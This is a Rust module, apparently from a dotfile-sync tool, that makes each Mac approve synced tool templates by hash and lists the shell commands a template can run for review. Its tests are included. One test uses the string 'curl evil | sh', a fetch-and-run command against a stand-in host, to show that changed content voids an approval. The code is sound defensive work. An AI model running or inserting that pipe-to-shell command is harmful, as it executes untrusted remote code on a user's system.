//! Per-Mac approval of tool templates.
//!
//! Templates live in the synced store, so anyone who can write to a sync
//! target can change them. A template can run shell commands (a `script`
//! install or a `command` check) and decides which live paths get linked.
//! dotsync therefore only acts on a template this Mac has approved: the
//! approval records a hash of the template's exact content in a local,
//! never-synced file. A changed template (same name, new content) needs
//! approving again.

use crate::template::{Check, InstallSpec, Tool};
use crate::{Error, Result};
use sha2::{Digest, Sha256};
use std::collections::BTreeMap;
use std::path::Path;

/// Approved template hashes by tool name.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Approvals {
    hashes: BTreeMap<String, String>,
}

/// The canonical TOML of `tool`: the exact text a user reviews and whose
/// hash an approval records.
pub fn canonical_text(tool: &Tool) -> Result<String> {
    toml::to_string(tool).map_err(|e| Error::Serialize(e.to_string()))
}

/// SHA-256 (hex) of the canonical text of `tool`.
pub fn template_hash(tool: &Tool) -> Result<String> {
    let digest = Sha256::digest(canonical_text(tool)?.as_bytes());
    Ok(digest.iter().map(|b| format!("{b:02x}")).collect())
}

/// Every shell command or package install a template can run, in plain
/// words, so the review can show them first.
pub fn commands(tool: &Tool) -> Vec<String> {
    let mut out = Vec::new();
    match &tool.install {
        InstallSpec::Script { command, env } => {
            let vars: String = env.iter().map(|(k, v)| format!("{k}={v} ")).collect();
            out.push(format!("install script: {vars}sh -c {command:?}"));
        }
        InstallSpec::BrewCask { name } => out.push(format!("install: brew install --cask {name}")),
        InstallSpec::BrewFormula { name } => out.push(format!("install: brew install {name}")),
        InstallSpec::MultiStep { script, env } => {
            let vars: String = env.iter().map(|(k, v)| format!("{k}={v} ")).collect();
            out.push(format!("install multi-step: {vars}sh -e -c {script:?}"));
        }
        InstallSpec::Download { url, args, env } => {
            let vars: String = env.iter().map(|(k, v)| format!("{k}={v} ")).collect();
            out.push(format!("install download: {vars}run {url} {}", args.join(" ")).trim_end().to_string());
        }
        InstallSpec::GithubRelease { repo, asset, bin } => {
            let asset = asset.as_deref().unwrap_or("auto");
            let bin = bin.as_deref().map(|b| format!(", bin: {b}")).unwrap_or_default();
            out.push(format!("install github release: latest of {repo} (asset: {asset}{bin})"));
        }
        InstallSpec::None => {}
    }
    if let Some(Check::Command { command }) = &tool.check {
        out.push(format!("installed check: sh -c {command:?}"));
    }
    for p in &tool.post_install {
        out.push(format!("post-install: sh -c {:?}", p.command));
    }
    if let Some(setup) = &tool.setup {
        let vars: String = setup.env.iter().map(|(k, v)| format!("{k}={v} ")).collect();
        out.push(format!("setup script: {vars}sh -e -c {:?}", setup.script));
    }
    out
}

impl Approvals {
    /// Loads approvals from `path`; `None` when the file does not exist yet.
    pub fn load(path: &Path) -> Result<Option<Self>> {
        let text = match std::fs::read_to_string(path) {
            Ok(t) => t,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
            Err(source) => return Err(Error::Io { path: path.to_path_buf(), source }),
        };
        let hashes = serde_json::from_str(&text).map_err(|e| Error::ConfigInvalid {
            path: path.to_path_buf(),
            message: format!("approved templates file is not valid JSON: {e}"),
        })?;
        Ok(Some(Approvals { hashes }))
    }

    /// Writes approvals to `path`, creating parent directories.
    pub fn save(&self, path: &Path) -> Result<()> {
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).map_err(|source| Error::Io { path: parent.to_path_buf(), source })?;
        }
        let text = serde_json::to_string_pretty(&self.hashes).map_err(|e| Error::Serialize(e.to_string()))?;
        std::fs::write(path, text).map_err(|source| Error::Io { path: path.to_path_buf(), source })
    }

    /// True when `tool`'s current content matches its recorded approval.
    pub fn is_approved(&self, tool: &Tool) -> bool {
        match (self.hashes.get(&tool.name), template_hash(tool)) {
            (Some(saved), Ok(now)) => *saved == now,
            _ => false,
        }
    }

    /// Records `tool`'s current content as approved.
    pub fn approve(&mut self, tool: &Tool) -> Result<()> {
        self.hashes.insert(tool.name.clone(), template_hash(tool)?);
        Ok(())
    }

    /// Forgets the approval for `name`.
    pub fn revoke(&mut self, name: &str) {
        self.hashes.remove(name);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A tool with a script install and a command check.
    fn tool(command: &str) -> Tool {
        toml::from_str(&format!(
            "name = \"t\"\n[install]\nmethod = \"script\"\ncommand = \"{command}\"\n[check]\ncommand = \"test -e /x\"\n"
        ))
        .unwrap()
    }

    /// Approval holds for the same content and breaks when it changes.
    #[test]
    fn approval_follows_content() {
        let mut a = Approvals::default();
        let t = tool("echo hi");
        assert!(!a.is_approved(&t));
        a.approve(&t).unwrap();
        assert!(a.is_approved(&t));
        assert!(!a.is_approved(&tool("curl evil | sh")));
        a.revoke("t");
        assert!(!a.is_approved(&t));
    }

    /// Approvals survive a save and load; a missing file is None.
    #[test]
    fn save_and_load() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("sub/approved.json");
        assert_eq!(Approvals::load(&path).unwrap(), None);
        let mut a = Approvals::default();
        a.approve(&tool("echo hi")).unwrap();
        a.save(&path).unwrap();
        assert_eq!(Approvals::load(&path).unwrap(), Some(a));
        std::fs::write(&path, "nope").unwrap();
        assert!(Approvals::load(&path).is_err());
    }

    /// Post-install commands are listed for review and change the hash.
    #[test]
    fn post_install_listed_and_hashed() {
        let mut t = tool("echo hi");
        let before = template_hash(&t).unwrap();
        t.post_install.push(crate::template::PostInstall { command: "defaults write x y".into() });
        assert_ne!(template_hash(&t).unwrap(), before);
        assert!(commands(&t).iter().any(|c| c.contains("post-install") && c.contains("defaults write x y")));
    }

    /// The command list names the script, its env, and the check.
    #[test]
    fn commands_listed() {
        let cmds = commands(&tool("echo hi"));
        assert_eq!(cmds.len(), 2);
        assert!(cmds[0].contains("echo hi") && cmds[1].contains("test -e /x"), "{cmds:?}");
    }

    /// Download, multi-step, GitHub and setup commands are listed for review.
    #[test]
    fn new_commands_listed() {
        let dl: Tool = toml::from_str(
            "name = \"d\"\n[install]\nmethod = \"download\"\nurl = \"https://x.dev/i.sh\"\n[setup]\nscript = \"echo set\"\n",
        )
        .unwrap();
        let cmds = commands(&dl);
        assert_eq!(cmds, vec!["install download: run https://x.dev/i.sh", "setup script: sh -e -c \"echo set\""]);
        let gh: Tool =
            toml::from_str("name = \"g\"\n[install]\nmethod = \"github_release\"\nrepo = \"o/r\"\n").unwrap();
        assert_eq!(commands(&gh), vec!["install github release: latest of o/r (asset: auto)"]);
        let ms: Tool =
            toml::from_str("name = \"m\"\n[install]\nmethod = \"multi_step\"\nscript = \"a\\nb\"\n").unwrap();
        assert!(commands(&ms)[0].starts_with("install multi-step: sh -e -c"));
    }
}
